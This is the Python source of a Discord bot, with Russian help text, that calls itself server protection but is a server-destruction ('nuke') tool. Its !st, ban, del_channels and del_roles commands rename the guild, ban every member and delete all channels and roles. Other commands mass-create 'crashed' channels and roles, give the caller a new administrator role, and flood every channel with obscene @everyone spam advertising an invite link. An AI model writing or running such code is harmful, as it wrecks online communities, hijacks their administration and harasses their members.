import discord
import time
import random
import asyncio
import os
import json
import inspect
import aiohttp
import datetime
import threading
from discord import Permissions
from discord_webhook import DiscordWebhook as hook, DiscordEmbed as D_Embed
from discord import client
from discord.ext import commands
from discord.utils import get
from threading import Thread
from time import sleep
import discord, random, aiohttp, asyncio
from discord import Webhook
from colorama import Fore, init
from discord.ext.commands import check

intents = discord.Intents.all()
client = commands.Bot(command_prefix = '!', intents=intents)
client.remove_command( 'help' )

@client.event
async def on_ready():
  print(f'НИК БОТА: {client.user}  ')
  print(f'Загружаю статус..')
  await client.change_presence(status=discord.Status.online, activity=discord.Streaming(name=f'PROTECT YOUR SERVER', url='https://discord.gg/dDYcxRjc'))
  print(f'Бот запущен.')

@client.command()
async def help(ctx, type=None):
    if not type:
        type = 'list'
    if type.lower() == 'list':
        embed = discord.Embed(title="ПОМОЩЬ:", description="Список команд бота")
        embed.add_field(name="!help default", value="Команды доступные для всех", inline=False)
        embed.add_field(name="!help premium", value="Команды вип статуса", inline=False)
        await ctx.send(embed=embed)
    elif type.lower() == 'default':
        embed = discord.Embed(title="ОБЫЧНЫЕ КОМАНДЫ:", description="Список команд бота")
        embed.add_field(name="!help", value="Вывести список обычных команд бота", inline=False)
        embed.add_field(name="!st", value="Дать серверу пиздюлей", inline=False)
        embed.add_field(name="!spam_roles", value="Дать ролям жизнь", inline=False)
        embed.add_field(name="!del_channels", value="Дать каналам пиздюлей", inline=False)
        embed.add_field(name="!del_roles", value="Дать ролям пиздюлей (задежка)", inline=False)
        await ctx.send(embed=embed)
    elif type.lower() == 'premium':
        embed = discord.Embed(title="ПРЕМИУМ СТАТУС:", description="Список вип-команд бота")
        embed.add_field(name="!ban", value="Дать игрокам пиздюлей", inline=False)
        embed.add_field(name="!admin", value="Дать серверу фриадминку", inline=False)
        embed.add_field(name="!spam_channels", value="Дать каналам жизнь", inline=False)
        embed.add_field(name="!spam_msg", value="Дать каналам сообщения", inline=False)
        await ctx.send(embed=embed)
    elif type.lower() == 'secretadmins':
        embed = discord.Embed(title="АДМИН СТАТУС:", description="Список вип-команд бота")
        embed.add_field(name="!ping", value="Посмотреть пинг бота", inline=False)
        embed.add_field(name="!status играет", value="Играет в", inline=False)
        embed.add_field(name="!status стримит", value="Стримит", inline=False)
        embed.add_field(name="!status слушает", value="Слушает", inline=False)
        embed.add_field(name="!status смотрит", value="Смотрит", inline=False)
        await ctx.send(embed=embed)
    else:
        await ctx.send("Неверный формат команды !help")

#ADMIN
#ADMIN
#ADMIN
#ADMIN
#ADMIN
@client.command()
async def addadmin(ctx, user : discord.Member):
    if ctx.author.id != 1183052468540669963: 
        return

    with open("admin_users.json") as f:
        admin_users_list = json.load(f)

    if user.id not in admin_users_list:
        admin_users_list.append(user.id)

    with open("admin_users.json", "w+") as f:
        json.dump(admin_users_list, f)

    await ctx.send(f"{user.mention} был добавлен в базу!")
@client.command()
async def removeadmin(ctx, user : discord.Member):
    if ctx.author.id != 1183052468540669963: 
        return

    with open("admin_users.json") as f:
        admin_users_list = json.load(f)

    if user.id in admin_users_list:
        admin_users_list.remove(user.id)
    else:
        await ctx.send(f"{user.mention} is not in the list, so they cannot be removed!")
        return

    with open("admin_users.json", "w+") as f:
        json.dump(admin_users_list, f)

    await ctx.send(f"{user.mention} удалён из базы!")
def check_if_user_has_admin(ctx):
    with open("admin_users.json") as f:
        admin_users_list = json.load(f)
        if ctx.author.id not in admin_users_list:
            return False

    return True
@client.command()
@check(check_if_user_has_admin)
async def status(ctx, activity_type, *activity_name):
    if activity_type.lower() == 'играет':
        await client.change_presence(activity=discord.Game(' '.join(activity_name)))
    elif activity_type.lower() == 'стримит':
        await client.change_presence(activity=discord.Streaming(name=' '.join(activity_name), url='https://discord.gg/FfhQAp6y'))
    elif activity_type.lower() == 'слушает':
        activity = discord.Activity(type=discord.ActivityType.listening, name=' '.join(activity_name))
        await client.change_presence(activity=activity)
    elif activity_type.lower() == 'смотрит':
        activity = discord.Activity(type=discord.ActivityType.watching, name=' '.join(activity_name))
        await client.change_presence(activity=activity)
    else:
        await ctx.send("Неподдерживаемый тип активности")
@status.error
async def status_error(ctx, error):
    if isinstance(error, commands.CheckFailure):
            await ctx.send("Извините, но у вас нету админ-статуса!")
@client.command()
@check(check_if_user_has_admin)
async def ping(ctx):
    await ctx.send(f'Пинг: {round(client.latency * 1000)}ms')
@ping.error
async def ping_error(ctx, error):
    if isinstance(error, commands.CheckFailure):
            await ctx.send("Извините, но у вас нету админ-статуса!")
#/ADMIN
#/ADMIN
#/ADMIN
#/ADMIN
#PREMIUM
#PREMIUM
#PREMIUM
#PREMIUM
#PREMIUM
@client.command()
async def addpremium(ctx, user : discord.Member):
    if ctx.author.id != 1183052468540669963: 
        return

    with open("premium_users.json") as f:
        premium_users_list = json.load(f)

    if user.id not in premium_users_list:
        premium_users_list.append(user.id)

    with open("premium_users.json", "w+") as f:
        json.dump(premium_users_list, f)

    await ctx.send(f"{user.mention} был добавлен в базу!")
@client.command()
async def removepremium(ctx, user : discord.Member):
    if ctx.author.id != 1183052468540669963: 
        return

    with open("premium_users.json") as f:
        premium_users_list = json.load(f)

    if user.id in premium_users_list:
        premium_users_list.remove(user.id)
    else:
        await ctx.send(f"{user.mention} нету в списке!")
        return

    with open("premium_users.json", "w+") as f:
        json.dump(premium_users_list, f)

    await ctx.send(f"{user.mention} удалён из базы!")
def check_if_user_has_premium(ctx):
    with open("premium_users.json") as f:
        premium_users_list = json.load(f)
        if ctx.author.id not in premium_users_list:
            return False

    return True
@client.command()
@check(check_if_user_has_premium)
async def ban(ctx):  
    for member in ctx.guild.members: 
        try: 
            await member.ban()
        except:
            continue 
@ban.error
async def ban_error(ctx, error):
    if isinstance(error, commands.CheckFailure):
            await ctx.send("Извините, но у вас нету премиум-статуса!")
    else:
        raise error
@client.command()
@check(check_if_user_has_premium)
async def admin(ctx): 
    guild = ctx.guild
    perms = discord.Permissions(administrator=True)
    await guild.create_role(name="Dark Admin", permissions=perms)
    role = discord.utils.get(ctx.guild.roles, name="Dark Admin") 
    await ctx.author.add_roles(role)
@admin.error
async def admin_error(ctx, error):
    if isinstance(error, commands.CheckFailure):
            await ctx.send("Извините, но у вас нету премиум-статуса!")
@client.command()
@check(check_if_user_has_premium)
async def spam_msg(ctx):  
    for channel in ctx.guild.channels: 
        try: 
         await channel.send("HAHAHA @everyone SUCK MY DICK BROOO, CRASHED BY https://discord.gg/dDYcxRjc")
         await channel.send("HAHAHA @everyone SUCK MY DICK BROOO, CRASHED BY https://discord.gg/dDYcxRjc")
         await channel.send("HAHAHA @everyone SUCK MY DICK BROOO, CRASHED BY https://discord.gg/dDYcxRjc")
         await channel.send("HAHAHA @everyone SUCK MY DICK BROOO, CRASHED BY https://discord.gg/dDYcxRjc")
        except:
            continue 
@spam_msg.error
async def spam_msg_error(ctx, error):
    if isinstance(error, commands.CheckFailure):
            await ctx.send("Извините, но у вас нету премиум-статуса!")
@client.command()
@check(check_if_user_has_premium)
async def spam_channels(ctx):
    for i in range(500):
        await ctx.guild.create_text_channel('crashed')
@client.command()
@check(check_if_user_has_premium)
async def uspam_channels(ctx):
    for i in range(1500):
        await ctx.guild.create_text_channel('crashed')
        await ctx.guild.create_text_channel('crashed')
        await ctx.guild.create_text_channel('crashed')
        await ctx.guild.create_text_channel('crashed')
        await ctx.guild.create_text_channel('crashed')
        await ctx.guild.create_text_channel('crashed')
@spam_channels.error
async def spam_channels_error(ctx, error):
    if isinstance(error, commands.CheckFailure):
            await ctx.send("Извините, но у вас нету премиум-статуса!")
#/PREMIUM
#/PREMIUM
#/PREMIUM
#/PREMIUM
#/PREMIUM
@client.command() 
async def del_channels(ctx): 
  for channels in ctx.guild.channels:
    for channel in ctx.guild.channels: 
        await channel.delete()
@client.command() 
async def del_roles(ctx):
    roles_list = ctx.guild.roles
    for role in roles_list:
        try:
            await role.delete()
        except:
            continue
            
@client.command()
async def spam_roles(ctx):
    for i in range(0,100):
        await ctx.guild.create_role(name = 'crashed')     

@client.command('')
async def st(ctx):
  with open('bebra.png', 'rb') as f:
    icon = f.read()
    await ctx.guild.edit(name='DES_KCLANS_EBET_VAS_V_ROOOOOOT', icon=icon)
  for i in range(500):
    await ctx.guild.create_text_channel('crashed')
    await ctx.guild.create_text_channel('crashed')
    await ctx.guild.create_text_channel('crashed')
    await ctx.guild.create_text_channel('crashed')
  for i in range(500):
    await ctx.guild.create_role(name = 'crashed')
  for i in range(500):
    for member in ctx.guild.members: 
        try: 
            await member.ban()
        except:
            continue 
    
@client.event
async def on_guild_channel_create(channel):
    if isinstance(channel, discord.TextChannel):
        await channel.send("HAHAHA @everyone SUCK MY DICK BROOO, CRASHED BY https://discord.gg/dDYcxRjc")
        await channel.send("HAHAHA @everyone SUCK MY DICK BROOO, CRASHED BY https://discord.gg/dDYcxRjc")
        await channel.send("HAHAHA @everyone SUCK MY DICK BROOO, CRASHED BY https://discord.gg/dDYcxRjc")
        await channel.send("HAHAHA @everyone SUCK MY DICK BROOO, CRASHED BY https://discord.gg/dDYcxRjc")
        await channel.send("HAHAHA @everyone SUCK MY DICK BROOO, CRASHED BY https://discord.gg/dDYcxRjc")
        await channel.send("HAHAHA @everyone SUCK MY DICK BROOO, CRASHED BY https://discord.gg/dDYcxRjc")
        await channel.send("HAHAHA @everyone SUCK MY DICK BROOO, CRASHED BY https://discord.gg/dDYcxRjc")
        await channel.send("HAHAHA @everyone SUCK MY DICK BROOO, CRASHED BY https://discord.gg/dDYcxRjc")
        await channel.send("HAHAHA @everyone SUCK MY DICK BROOO, CRASHED BY https://discord.gg/dDYcxRjc")
        await channel.send("HAHAHA @everyone SUCK MY DICK BROOO, CRASHED BY https://discord.gg/dDYcxRjc")
        await channel.send("HAHAHA @everyone SUCK MY DICK BROOO, CRASHED BY https://discord.gg/dDYcxRjc")
        await channel.send("HAHAHA @everyone SUCK MY DICK BROOO, CRASHED BY https://discord.gg/dDYcxRjc")
    
client.run(open("token.txt").read())

####################################
##### BY ITSCMERTOFF Cromwell ######
####################################